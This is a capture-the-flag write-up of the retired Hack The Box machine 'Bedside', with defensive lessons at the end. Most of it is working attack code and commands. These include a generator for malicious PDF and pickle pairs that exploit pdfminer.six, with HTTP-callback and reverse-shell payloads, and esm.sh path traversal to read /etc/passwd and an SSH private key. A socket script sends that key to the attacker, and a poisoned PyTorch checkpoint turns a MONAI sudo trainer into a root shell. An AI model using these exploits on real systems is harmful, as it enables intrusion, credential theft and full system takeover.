---
title: "Hack The Box — Bedside"
summary: "Follow Bedside from a malicious PDF upload to container access, an SSH key exposed by esm.sh, and a poisoned MONAI checkpoint loaded by a root training process."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-26
publishedAt: 2026-12-26T23:51:00+02:00
tags:
  - virtual-host-enumeration
  - file-upload
  - insecure-deserialization
  - path-traversal
  - docker
  - sudo
  - privilege-escalation
tools:
  - Nmap
  - ffuf
  - curl
  - Python
  - Netcat
  - OpenSSH
  - PyTorch
cves:
  - CVE-2025-64512
  - CVE-2025-59341
  - CVE-2025-58756
htbUrl: "https://app.hackthebox.com/machines/Bedside"
cover: "/images/writeups/hackthebox/machines/bedside/cover.png"
coverAlt: "Bedside machine artwork showing a robotic doctor holding a syringe inside an orange ring"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box Machine. Bedside was confirmed as Retired on an official HTB page before publication. Flags, private-key contents, callback identifiers, and instance-specific VPN addresses are omitted. Terminal excerpts are sanitized text rather than screenshots containing secrets.

## Executive summary

Bedside connects three unsafe trust decisions. A medical research portal accepts a gzip-compressed pickle and a PDF that makes `pdfminer.six` deserialize it, giving code execution as `datawrangler` inside a container. From that shell, an `esm.sh` service on loopback exposes host files through path traversal, including the `developer` account's SSH key. On the host, `developer` can run one Python training script as root. The script loads the newest checkpoint from a datastore that `datawrangler` can modify through a container bind mount. A poisoned PyTorch checkpoint replaces the privileged trainer with a root shell.

The final exploit also requires the trainer to reach its checkpoint-loading stage. In this instance, text files in the training dataset caused an image-reader exception first. Preserving those files outside the recursively scanned input directory and supplying one valid image allowed execution to reach the vulnerable loader.

This walkthrough is based on the observed solve and upstream advisories. The supplied machine description identified the three CVEs in advance; the filesystem paths, reachable services, accounts, sudo rule, and preprocessing failure were verified on the instance. The foothold generator below consolidates the tested probes into one self-contained script.

## Target information

| Item | Value |
| --- | --- |
| Target | Bedside |
| Platform | Hack The Box, [machine profile](https://app.hackthebox.com/machines/Bedside) |
| Difficulty | Medium |
| Operating system | Linux |
| Main website | `bedside.htb` |
| Research portal | `research.bedside.htb` |
| Initial account | `datawrangler`, UID `988`, group `dataops` |
| Host account | `developer`, UID `1000` |
| Shared datastore | `/datastore` |
| Privileged entry point | `/usr/bin/python3 /opt/trainer/bedside_trainer.py` |

Use three clearly separated terminals as the solve progresses: **Kali**, the **container shell**, and the **developer SSH session**. Environment variables set on Kali do not automatically exist in either remote shell.

On Kali, substitute your current machine and VPN addresses. Repeat these exports in any new Kali terminal that uses the variables, and work from the same lab directory:

```bash
export TARGET_IP='<MACHINE_IP>'
export KALI_IP='<YOUR_TUN0_IP>'
mkdir -p recon work
```

Requirements are Nmap, ffuf, SecLists, curl, Python 3, Netcat, and an SSH client. The foothold generator uses only Python's standard library. The checkpoint is generated on the host later, using its already-installed PyTorch package.

## Enumeration

### Scan the exposed services

```bash
nmap -sC -sV -T4 -p- -oA recon/full "$TARGET_IP"
```

The observed service results were:

```text
PORT     STATE     SERVICE  VERSION
22/tcp   open      ssh      OpenSSH 10.0p2 Debian 7+deb13u4
80/tcp   open      http     Apache httpd 2.4.68
3000/tcp filtered ppp

HTTP redirect: http://bedside.htb/
```

The original scan used `-T5` and reported a retransmission warning. The command above uses `-T4` for a less aggressive repeat. The `ppp` label on filtered TCP/3000 is not a verified service fingerprint; the service behind that port is identified from inside the target later.

### Discover the research virtual host

First establish how Apache responds to an unknown hostname:

```bash
curl -sS -D recon/baseline.headers \
  -o recon/baseline.html \
  -H 'Host: nonexistent-92841.bedside.htb' \
  "http://$TARGET_IP/"

cat recon/baseline.headers
wc -c recon/baseline.html
```

The baseline was a `301` redirect to `http://bedside.htb/`, with a 362-byte body. Fuzz the `Host` header rather than relying on public DNS:

```bash
ffuf \
  -u "http://$TARGET_IP/" \
  -H 'Host: FUZZ.bedside.htb' \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -mc all -ac -t 30 -rate 100 \
  -of json -o recon/vhosts.json
```

```text
research  [Status: 200, Size: 3152, Words: 313, Lines: 80]
```

Retrieve the portal using curl's per-request hostname mapping:

```bash
curl -sS \
  --resolve "research.bedside.htb:80:$TARGET_IP" \
  -D recon/research.headers \
  -o recon/research.html \
  http://research.bedside.htb/

cat recon/research.headers
rg -n -i 'form|action=|input|upload|dataset|pdf|script' recon/research.html
```

The relevant evidence was:

```text
HTTP/1.1 200 OK
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Content-Type: text/html; charset=UTF-8
```

```html
<form method="post" enctype="multipart/form-data">
<input type="file" name="uploadFile" required>
```

The form has no `action`, so it posts to the current page. The portal advertises medical-image and PDF uploads and says that collections can be uploaded as archives. **The header exposes the parser's name, not its version.** Vulnerability confirmation comes from behavior, not a version number inferred from that header.

### Findings

- `research.bedside.htb` serves a distinct upload application.
- Multipart uploads use the field name `uploadFile`.
- `/uploads/` returns `403`, but known files beneath it can be retrieved directly.
- A `.pickle.gz` file is accepted despite the narrower list of formats displayed on the page.
- Accepting an upload does not prove that the backend has parsed it successfully.

Confirm the compressed-pickle upload with a data-only object first:

```bash
python3 - <<'PY'
import gzip
import pickle
from pathlib import Path

Path("work").mkdir(exist_ok=True)
with gzip.open("work/format-check.pickle.gz", "wb") as output:
    pickle.dump({"probe": "BEDSIDE_FORMAT_CHECK"}, output, protocol=4)
PY

curl -sS \
  --resolve "research.bedside.htb:80:$TARGET_IP" \
  -F 'uploadFile=@work/format-check.pickle.gz;type=application/gzip' \
  -o recon/format-check-upload.html \
  http://research.bedside.htb/

rg 'class="message"' recon/format-check-upload.html

curl -fsS \
  --resolve "research.bedside.htb:80:$TARGET_IP" \
  -o recon/format-check.download \
  http://research.bedside.htb/uploads/format-check.pickle.gz

cmp work/format-check.pickle.gz recon/format-check.download
```

The response reported `File uploaded successfully: format-check.pickle.gz`, and `cmp` confirmed an identical download. Directory listing being disabled did not prevent direct access to uploaded files.

## Initial access

### Understand the PDF-to-pickle path

[CVE-2025-64512](https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp) concerns unsafe deserialization in the CMap loader. A crafted PDF font encoding can select a gzip-compressed pickle outside the intended CMap directory. The loader appends `.pickle.gz` to the referenced name and deserializes the contents.

On this Linux target, the pickle must be reachable through the parser's filesystem. An arbitrary HTTP URL in the PDF is not sufficient. The successful directory in this solve was:

```text
/var/www/research.bedside.htb/uploads
```

That path was established by testing candidate paths and observing a callback from the corresponding payload. It was not disclosed by the original upload response. The reproducer below uses the confirmed path and exposes `--upload-dir` if another instance differs.

### Create a self-contained foothold generator

Save the following as `make_bedside_pair.py` on **Kali**. It creates a PDF with a valid cross-reference table and its matching compressed pickle. It does not deserialize either file locally.

```python
#!/usr/bin/env python3
import argparse
import gzip
import pickle
import secrets
from pathlib import Path, PurePosixPath


def build_pdf(cmap_path):
    name = b"/" + b"".join(
        f"#{value:02X}".encode() for value in cmap_path.encode()
    )
    stream = b"BT /F1 12 Tf 72 720 Td <0041> Tj ET\n"
    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
        b"/Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>",
        b"<< /Length %d >>\nstream\n" % len(stream)
        + stream + b"endstream",
        b"<< /Type /Font /Subtype /Type0 /BaseFont /Probe "
        b"/Encoding " + name + b" /DescendantFonts [6 0 R] >>",
        b"<< /Type /Font /Subtype /CIDFontType2 /BaseFont /Probe "
        b"/CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) "
        b"/Supplement 0 >> /FontDescriptor 7 0 R /DW 1000 >>",
        b"<< /Type /FontDescriptor /FontName /Probe /Flags 4 "
        b"/FontBBox [0 0 1000 1000] /ItalicAngle 0 /Ascent 800 "
        b"/Descent -200 /CapHeight 700 /StemV 80 >>",
    ]
    data = bytearray(b"%PDF-1.4\n")
    offsets = []
    for number, obj in enumerate(objects, 1):
        offsets.append(len(data))
        data.extend(f"{number} 0 obj\n".encode() + obj + b"\nendobj\n")
    xref = len(data)
    data.extend(b"xref\n0 8\n0000000000 65535 f \n")
    for offset in offsets:
        data.extend(f"{offset:010d} 00000 n \n".encode())
    data.extend(
        f"trailer\n<< /Size 8 /Root 1 0 R >>\n"
        f"startxref\n{xref}\n%%EOF\n".encode()
    )
    return bytes(data)


parser = argparse.ArgumentParser()
parser.add_argument("--mode", choices=("callback", "shell"), required=True)
parser.add_argument("--lhost", required=True)
parser.add_argument("--lport", type=int, required=True)
parser.add_argument(
    "--upload-dir", default="/var/www/research.bedside.htb/uploads"
)
args = parser.parse_args()
run_id = secrets.token_hex(6)
name = f"bedside-{args.mode}-{run_id}"
out = Path("work")
out.mkdir(exist_ok=True)

if args.mode == "callback":
    callback = f"http://{args.lhost}:{args.lport}/bedside-proof"
    code = (
        "import os, urllib.request, urllib.parse\n"
        f"evidence = {{'run': {run_id!r}, 'uid': os.getuid(), "
        "'euid': os.geteuid(), 'cwd': os.getcwd()}\n"
        "client = urllib.request.build_opener(urllib.request.ProxyHandler({}))\n"
        "try:\n"
        f"    client.open({callback!r} + '?' + "
        "urllib.parse.urlencode(evidence), timeout=5).close()\n"
        "except Exception:\n"
        "    pass\n"
    )
else:
    child = (
        "import socket, os, pty\n"
        f"s = socket.create_connection(({args.lhost!r}, "
        f"{args.lport}), timeout=10)\n"
        "s.settimeout(None)\n"
        "for fd in (0, 1, 2):\n"
        "    os.dup2(s.fileno(), fd)\n"
        "pty.spawn('/bin/bash')\n"
    )
    once_file = f"/tmp/{name}.started"
    code = (
        "import os, subprocess, sys\n"
        "try:\n"
        f"    fd = os.open({once_file!r}, "
        "os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)\n"
        "except FileExistsError:\n"
        "    pass\n"
        "else:\n"
        "    os.close(fd)\n"
        f"    subprocess.Popen([sys.executable, '-c', {child!r}], "
        "stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, "
        "stderr=subprocess.DEVNULL, start_new_session=True)\n"
    )
    print("One-attempt marker:", once_file)

# Execute the operation, then return the dictionary expected by the CMap loader.
expression = (
    f"(__import__('builtins').exec({code!r}), "
    "{'CODE2CID': {}, 'IS_VERTICAL': False})[1]"
)


class CMapPayload:
    def __reduce__(self):
        return eval, (expression,)


(out / f"{name}.pickle.gz").write_bytes(
    gzip.compress(pickle.dumps(CMapPayload(), protocol=4))
)
(out / f"{name}.pdf").write_bytes(
    build_pdf(str(PurePosixPath(args.upload_dir) / name))
)
(out / "bedside-last-name.txt").write_text(name)
print("Created:", out / f"{name}.pickle.gz", out / f"{name}.pdf")
print("Run identifier:", run_id)
```

Define this upload helper in the **Kali shell**. It sends the pickle before the PDF and saves each response for inspection:

```bash
upload_bedside_pair() {
  BEDSIDE_NAME=$(cat work/bedside-last-name.txt)
  for upload_ext in pickle.gz pdf
  do
    case "$upload_ext" in
      pdf) upload_mime='application/pdf' ;;
      *) upload_mime='application/gzip' ;;
    esac
    curl -fsS --max-time 30 \
      --resolve "research.bedside.htb:80:$TARGET_IP" \
      -F "uploadFile=@work/${BEDSIDE_NAME}.${upload_ext};type=${upload_mime}" \
      -o "recon/${BEDSIDE_NAME}.${upload_ext}.response.html" \
      http://research.bedside.htb/
    rg 'class="message"' "recon/${BEDSIDE_NAME}.${upload_ext}.response.html"
  done
}
```

### Confirm execution with an HTTP callback

In a separate **Kali terminal**, start a listener serving an empty directory:

```bash
mkdir -p work/callback-root
python3 -m http.server 8000 \
  --bind 0.0.0.0 --directory work/callback-root
```

In the Kali shell where the variables and upload helper are defined:

```bash
python3 make_bedside_pair.py \
  --mode callback --lhost "$KALI_IP" --lport 8000

upload_bedside_pair
```

Allow time for background processing. The observed callback reported:

```text
GET /bedside-proof?run=<RUN_ID>&uid=988&euid=988&cwd=%2Fapp
```

Match the run identifier to the generator's output. A `404` in the listener log is expected: the request reached Kali, but `/bedside-proof` is not a real file. The incoming request with runtime process information is the execution evidence.

This avoids the extra assumption made by an earlier file-marker test: a process may execute code without being able to create a marker in a web-accessible upload directory. The exact reason the initial marker was not visible was not established.

### Obtain the container shell

Keep the callback server separate from the shell listener. On **Kali**:

```bash
nc -lvnp 4444
```

Generate and upload a new pair from the other Kali terminal:

```bash
python3 make_bedside_pair.py \
  --mode shell --lhost "$KALI_IP" --lport 4444

upload_bedside_pair
```

The shell payload launches a detached Python child, connects to the listener, attaches the connection to standard input/output/error, and starts Bash through a pseudo-terminal. A uniquely named marker in `/tmp` limits repeated processing of the same PDF to one launch attempt. If the listener was not ready, generate a fresh pair instead of expecting that same pair to retry.

The connection arrived as:

```text
datawrangler@data-wrangler:/app$ id
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

If the terminal displays literal bracketed-paste sequences such as `^[[200~`, type this once rather than pasting another large block:

```bash
bind 'set enable-bracketed-paste off'
```

For a fuller terminal upgrade, suspend the local Netcat process with `Ctrl+Z`, run `stty raw -echo; fg` on Kali, then press Enter. In the remote shell, set `export TERM=xterm`. After the connection ends, use `stty sane` on Kali if local echo remains disabled.

## Privilege escalation

### Enumerate the container and shared filesystem

Run inside the **container shell**:

```bash
id
hostname
pwd
ls -la /app
ls -l /.dockerenv
ip route
ss -lnt
findmnt -rn -o TARGET,SOURCE,FSTYPE
```

Not every minimal container includes `ip` or `ss`; their absence is not an exploit failure. The relevant observed mounts were:

```text
/                                      overlay                                overlay
/datastore                             /dev/sda4[/datastore]                    ext4
/var/www/research.bedside.htb/uploads    /dev/sda4[/var/www/research.bedside.htb/uploads] ext4
```

`/app` contained `pdf_watcher.py` and `requirements.txt`. Keep this shell open: the shared datastore will be needed after obtaining the host account. `sudo` was not installed in the container; the exploitable sudo rule belongs to `developer` on the host.

### Read host files through esm.sh

From the **container**, test loopback TCP/3000:

```bash
curl -sS -i --max-time 5 http://127.0.0.1:3000/ | head -n 35
```

The service was reachable from this environment even though TCP/3000 was filtered in the external scan. Do not assume that every container shares this reachability; verify it on the instance.

[CVE-2025-59341](https://github.com/esm-dev/esm.sh/security/advisories/GHSA-49pv-gwxp-532r) documents a file-disclosure path in `esm.sh`. Preserve the traversal components with `--path-as-is`:

```bash
curl --path-as-is -sS -i --max-time 10 \
  'http://127.0.0.1:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```

The response was `200 OK`, with file contents including:

```text
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
```

The user flag was accessible through the same file-disclosure primitive:

```bash
curl --path-as-is -fsS --max-time 10 \
  'http://127.0.0.1:3000/pr/x/y@99/../../../../../../../../../../home/developer/user.txt?raw=1&module=1'
```

```text
[USER FLAG REDACTED]
```

### Retrieve the developer key and connect over SSH

From the **container**, try the common Ed25519 and RSA private-key filenames. The script checks the retrieved file's header before continuing; the key's contents do not belong in the write-up.

```bash
umask 077
BEDSIDE_KEY_FILE=$(mktemp /tmp/bedside-developer-key.XXXXXX)
export BEDSIDE_KEY_FILE

for key_kind in id_ed25519 id_rsa
do
  if curl --path-as-is -fsS --max-time 10 \
    "http://127.0.0.1:3000/pr/x/y@99/../../../../../../../../../../home/developer/.ssh/${key_kind}?raw=1&module=1" \
    -o "$BEDSIDE_KEY_FILE"
  then
    if head -n 1 "$BEDSIDE_KEY_FILE" | grep -q '^-----BEGIN .*PRIVATE KEY-----$'
    then
      printf 'Retrieved key file: %s\n' "$key_kind"
      break
    fi
  fi
done

head -n 1 "$BEDSIDE_KEY_FILE"
```

On **Kali**, receive the key into a file rather than copying it through terminal screenshots:

```bash
umask 077
nc -lvnp 9001 > developer.key
```

Back in the **container**, set the current Kali VPN address explicitly and transfer the key:

```bash
export KALI_IP='<YOUR_TUN0_IP>'

python3 - <<'PY'
import os
import socket
from pathlib import Path

data = Path(os.environ["BEDSIDE_KEY_FILE"]).read_bytes()
assert data and b"PRIVATE KEY-----" in data.splitlines()[0], "Invalid key file"
with socket.create_connection((os.environ["KALI_IP"], 9001), timeout=10) as conn:
    conn.sendall(data)
print("Key transferred")
PY
```

After the receiver exits, connect from **Kali**:

```bash
chmod 600 developer.key
ssh -o IdentitiesOnly=yes -i developer.key "developer@$TARGET_IP"
```

This gives a host session as `developer`. The transition used file disclosure followed by SSH authentication with the recovered key; it did not require a kernel-level container escape.

### Inspect the exact sudo rule and training script

Inside the **developer SSH session**:

```bash
id
sudo -l
ls -l /opt/trainer/bedside_trainer.py
sed -n '1,300p' /opt/trainer/bedside_trainer.py

/usr/bin/python3 - <<'PY'
import torch
import monai
print("PyTorch:", torch.__version__)
print("MONAI:", monai.__version__)
PY
```

The observed rule and versions were:

```text
(ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py

PyTorch: 2.5.0+cpu
MONAI: 1.5.0
```

The allowed command is the Python executable with the specific script argument. Appending `--epochs 0` changes the argument string and did not match the passwordless rule. Use the exact permitted invocation; `sudo -n` itself is a sudo option and does not add an argument to the trainer.

The important parts of the script were:

```python
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
STAGING_DIR = DATASTORE_ROOT / "staging"

def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None
```

After preparing data and constructing a model, it loads the selected checkpoint:

```python
latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
if latest_ckpt:
    loader = CheckpointLoader(
        load_path=str(latest_ckpt),
        load_dict={"model": model, "optimizer": optimizer},
        map_location=DEVICE
    )
    # The script constructs a minimal compatible engine here.
    loader(engine)
```

In the container, both relevant directories were writable by `datawrangler`:

```text
drwxrwx--- datawrangler dataops /datastore/checkpoints
drwxrwx--- datawrangler dataops /datastore/processed
```

The trust boundary is now explicit: an account in the container controls an artifact that a root process on the host will deserialize. The installed MONAI version falls within the affected range of [CVE-2025-58756](https://github.com/Project-MONAI/MONAI/security/advisories/GHSA-6vm5-6jv9-rjpj).

### Generate a checkpoint that opens a root shell

Use **developer's SSH session** to generate a genuine PyTorch checkpoint in a temporary directory. PyTorch is installed on the host; it is not required in the container.

```bash
export BEDSIDE_STAGE="$(mktemp -d /tmp/bedside-stage.XXXXXX)"

/usr/bin/python3 - <<'PY'
import os
from pathlib import Path
import torch

class RootShell:
    def __reduce__(self):
        return (os.execl, ("/bin/bash", "bash", "-p"))

output = Path(os.environ["BEDSIDE_STAGE"]) / "payload.pt"
torch.save({"model": RootShell(), "optimizer": {}, "epoch": 0}, output)
print("Created:", output)
PY

/usr/bin/python3 -m http.server 8765 \
  --bind 127.0.0.1 --directory "$BEDSIDE_STAGE"
```

Saving the object records its reconstruction operation; it does not execute `os.execl`. During unsafe loading, that operation replaces the privileged Python process with Bash. The shell's root privileges come from the trainer already running through sudo, not from `bash -p` creating privileges.

In the **container**, fetch the checkpoint through the reachable loopback network and place it in the shared directory:

```bash
BEDSIDE_PT="/datastore/checkpoints/bedside-root-$(date +%s).pt"

curl --noproxy '*' -fS --max-time 15 \
  http://127.0.0.1:8765/payload.pt \
  -o "$BEDSIDE_PT"

ls -lt /datastore/checkpoints/*.pt | head -n 5
```

Verify that the new `bedside-root-...pt` is the newest file. The script sorts by modification time, not by filename. Do not delete existing checkpoints to force selection. If another checkpoint has a later timestamp, inspect the discrepancy before invoking the trainer.

Return to **developer's SSH terminal**, stop the temporary HTTP server with `Ctrl+C`, and run:

```bash
sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

If the existing dataset is already valid, loading the checkpoint can open the root shell here. On the observed instance, preprocessing failed first, as described below.

### Resolve the preprocessing blocker without deleting the dataset

The first privileged run logged:

```text
Promoted 200 files from staging -> processed
Using 200 samples for training.
RuntimeError: LoadImage cannot find a suitable reader for file:
/datastore/processed/<DATASET-ID>.txt
```

The trainer includes `.txt` in its accepted extensions, but its image loader cannot interpret the promoted text files. It calls `build_model(dataloader)` before loading the checkpoint. Repeating the exploit cannot skip this earlier exception.

In the **container**, preserve the current processed dataset outside the scanned tree and create a valid 64 by 64 grayscale PNG using the standard library:

```bash
python3 - <<'PY'
from pathlib import Path
import tempfile
import struct
import zlib
import json

processed = Path("/datastore/processed")

def chunk(kind, data):
    return (
        struct.pack(">I", len(data)) + kind + data
        + struct.pack(">I", zlib.crc32(kind + data) & 0xffffffff)
    )

raw = b"".join(b"\x00" + bytes(range(64)) for _ in range(64))
png = b"\x89PNG\r\n\x1a\n"
png += chunk(b"IHDR", struct.pack(">IIBBBBB", 64, 64, 8, 0, 0, 0, 0))
png += chunk(b"IDAT", zlib.compress(raw))
png += chunk(b"IEND", b"")

backup = Path(tempfile.mkdtemp(
    prefix="bedside-dataset-backup-",
    dir="/datastore/checkpoints"
))
originals = backup / "originals"
originals.mkdir()
entries = list(processed.iterdir())
(backup / "manifest.json").write_text(json.dumps({
    "original_directory": str(processed),
    "entries": [entry.name for entry in entries],
    "test_image": "bedside-input.png"
}, indent=2))

for entry in entries:
    entry.rename(originals / entry.name)

(processed / "bedside-input.png").write_bytes(png)
print("BACKUP:", backup)
print("Preserved entries:", len(entries))
PY
```

Record the printed backup path. A backup beneath `/datastore/processed` would not work because the collector searches that directory recursively. The backup directory under `checkpoints` is not a top-level `*.pt` file, so it does not become the selected checkpoint.

Run the exact sudo command again from **developer's SSH session**:

```bash
sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

This time the observed sequence was:

```text
Device: cpu
Using 1 samples for training.
Auto-detected input features: 4096
Found checkpoint /datastore/checkpoints/bedside-root-<TIMESTAMP>.pt,
loading with CheckpointLoader (callable mode)...
root@bedside:/home/developer# whoami
root
```

Confirm the account and read the root flag:

```bash
id
cat /root/root.txt
```

```text
[ROOT FLAG REDACTED]
```

The model's 4,096 input features came from the single-channel 64 by 64 image. The malicious checkpoint then replaced the trainer with Bash before the training loop began.

### Restore the test changes

After recording the result, remove only the checkpoint created for this run. From the same **container shell** that set `BEDSIDE_PT`:

```bash
rm -- "$BEDSIDE_PT"
```

If the dataset workaround was needed, set `BEDSIDE_BACKUP` to the exact printed backup directory and restore its contents. This checks for name conflicts before moving anything and retains the manifest:

```bash
export BEDSIDE_BACKUP='/datastore/checkpoints/bedside-dataset-backup-<SUFFIX>'

python3 - <<'PY'
import json
import os
from pathlib import Path

backup = Path(os.environ["BEDSIDE_BACKUP"])
metadata = json.loads((backup / "manifest.json").read_text())
processed = Path(metadata["original_directory"])
assert processed == Path("/datastore/processed")
originals = backup / "originals"
sample = processed / metadata["test_image"]
entries = list(originals.iterdir())
conflicts = [entry.name for entry in entries
             if os.path.lexists(processed / entry.name)
             and processed / entry.name != sample]
if conflicts:
    raise SystemExit(f"Restore stopped; existing names: {conflicts}")
sample.unlink(missing_ok=True)
for entry in entries:
    entry.rename(processed / entry.name)
print("Restored entries:", len(entries))
print("Manifest retained at:", backup / "manifest.json")
PY
```

The restore returns the processed files to their pre-workaround location; it does not reverse the trainer's earlier promotion from `staging`. Stop temporary listeners when finished. Remove the per-run upload pairs and `/tmp` launch markers by their recorded names if cleaning the instance, rather than broadly deleting upload or datastore directories. Treat the recovered SSH key as lab access material and do not commit it with notes.

## What did not work

- **Inferring a parser version from the response header.** The observed header only said `pdfminer.six`. The CVE hypothesis was confirmed through execution behavior.
- **Assuming ZIP acceptance meant extraction.** A ZIP uploaded successfully, but its marker file was not found at the tested extracted paths. The working foothold uploaded the pickle directly and did not depend on archive extraction.
- **Treating a missing web marker as proof that the PDF exploit failed.** That test added filesystem-write and web-mapping assumptions. An HTTP callback established execution independently.
- **Assuming HTTP 200 meant parsing succeeded.** Both a valid PDF and a deliberately broken PDF returned the same upload-success message. The response did not expose a parsing result.
- **Using `path` as a Zsh loop variable.** In Kali's Zsh, `path` is tied to `PATH`; assigning it broke command lookup in that shell. Use descriptive variables such as `probe_url_path`. Opening a fresh terminal restores the normal shell environment; no curl reinstall is needed.
- **Relying only on ffuf automatic calibration.** Different 404 bodies survived calibration during directory enumeration. Adding `-fc 404` removed that noise. The completed scan found `index.php`, `javascript`, and `uploads`, not another application entry point.
- **Appending `--epochs 0` to the privileged command.** The additional script arguments did not match the observed `NOPASSWD` rule. The successful invocation was the exact Python-and-script pair.
- **Loading the checkpoint before fixing preprocessing.** The trainer builds its model first. The `.txt` reader exception had to be resolved before unsafe deserialization could occur.

## Attack path

1. Enumerate SSH and HTTP, then discover `research.bedside.htb` through Host-header fuzzing.
2. Verify that `.pickle.gz` uploads are preserved and directly retrievable.
3. Use a PDF CMap reference to deserialize an uploaded pickle and obtain `datawrangler` execution.
4. Reach loopback `esm.sh` from the container and disclose host files with path traversal.
5. Recover `developer`'s SSH key and authenticate to the host.
6. Identify the exact sudo trainer command and its newest-checkpoint selection logic.
7. Generate a PyTorch payload on the host and place it in the shared checkpoint directory from the container.
8. Preserve incompatible training inputs and provide one valid image so initialization reaches the checkpoint loader.
9. Run the authorized trainer as root; deserialization replaces it with a root Bash shell.

## Lessons learned

- **Serialized model artifacts are executable trust decisions.** A checkpoint filename or a model-training purpose does not make pickle safe. Apply the upstream fixes and use restricted loading modes where supported, while validating the complete loading path.
- **A constrained sudo command can still consume attacker-controlled input.** Review everything the permitted program reads, including checkpoints, configuration, plugins, and imported code—not just whether its own script is writable.
- **Container mounts and network access determine the practical boundary.** Here, a shared datastore joined a low-privilege writer to a root reader, while reachable loopback services exposed the host account's files.
- **Prove each stage with the right observation.** Upload acceptance, callback arrival, shell identity, and root execution are different facts. A negative result from one observation method can reflect an extra assumption in the test.
- **Read execution order before debugging the payload.** The checkpoint was valid for the intended exploit, but the trainer failed earlier. The traceback identified the actual blocker.
- **Preserve evidence and data when troubleshooting.** Moving the dataset to an external backup made the workaround reversible. Keeping the backup inside a recursively scanned directory would have left the failure in place.
- **Reduce privileged processing.** A training worker should not run as root merely because one optional hardware feature needs privilege, and a root process should not trust a checkpoint directory writable by a separate low-privilege service.

## References

- [Hack The Box — Bedside](https://app.hackthebox.com/machines/Bedside)
- [Official HTB page showing Bedside's Retired machine state, checked 26 December 2026](https://labs.hackthebox.com/achievement/machine/1587235/927)
- [pdfminer.six: CVE-2025-64512 / GHSA-wf5f-4jwr-ppcp](https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp)
- [esm.sh: CVE-2025-59341 / GHSA-49pv-gwxp-532r](https://github.com/esm-dev/esm.sh/security/advisories/GHSA-49pv-gwxp-532r)
- [MONAI: CVE-2025-58756 / GHSA-6vm5-6jv9-rjpj](https://github.com/Project-MONAI/MONAI/security/advisories/GHSA-6vm5-6jv9-rjpj)
